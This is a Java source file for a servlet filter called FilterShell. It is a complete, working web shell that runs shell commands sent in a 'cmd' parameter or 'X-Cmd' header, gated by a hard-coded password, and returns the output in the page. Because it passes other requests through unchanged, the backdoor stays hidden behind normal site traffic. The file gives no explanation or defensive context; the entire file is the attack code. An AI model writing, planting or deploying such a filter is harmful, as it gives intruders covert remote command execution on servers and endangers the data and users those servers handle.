package org.sample.filter;

import javax.servlet.*;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.*;

public class FilterShell implements Filter {

    private static final String PASSWORD = "p@ssw0rd";
    private static final String HEADER_CMD = "X-Cmd";

    @Override
    public void init(FilterConfig filterConfig) throws ServletException {}

    @Override
    public void doFilter(ServletRequest req, ServletResponse resp, FilterChain chain)
            throws IOException, ServletException {

        HttpServletRequest  request  = (HttpServletRequest) req;
        HttpServletResponse response = (HttpServletResponse) resp;

        String cmd = request.getParameter("cmd");
        String pass = request.getParameter("pass");

        if (cmd == null || cmd.isEmpty()) {
            cmd = request.getHeader(HEADER_CMD);
            pass = request.getHeader("X-Pass");
        }

        if (cmd != null && !cmd.isEmpty() && PASSWORD.equals(pass)) {
            try {
                String result = executeCommand(cmd);
                response.setContentType("text/html;charset=UTF-8");
                response.getWriter().write("<pre>" + escapeHtml(result) + "</pre>");
                return;
            } catch (Exception e) {
                response.getWriter().write("ERROR: " + e.getMessage());
                return;
            }
        }

        chain.doFilter(req, resp);
    }

    private String executeCommand(String cmd) throws Exception {
        boolean isWindows = System.getProperty("os.name").toLowerCase().contains("win");
        String[] command = isWindows
                ? new String[]{"cmd.exe", "/c", cmd}
                : new String[]{"/bin/sh", "-c", cmd};

        Process proc = Runtime.getRuntime().exec(command);
        StringBuilder output = new StringBuilder();

        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(proc.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
        }

        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(proc.getErrorStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                output.append("[ERR] ").append(line).append("\n");
            }
        }

        proc.waitFor();
        return output.toString().trim().isEmpty() ? "[no output]" : output.toString();
    }

    private String escapeHtml(String s) {
        return s.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    @Override
    public void destroy() {}
}
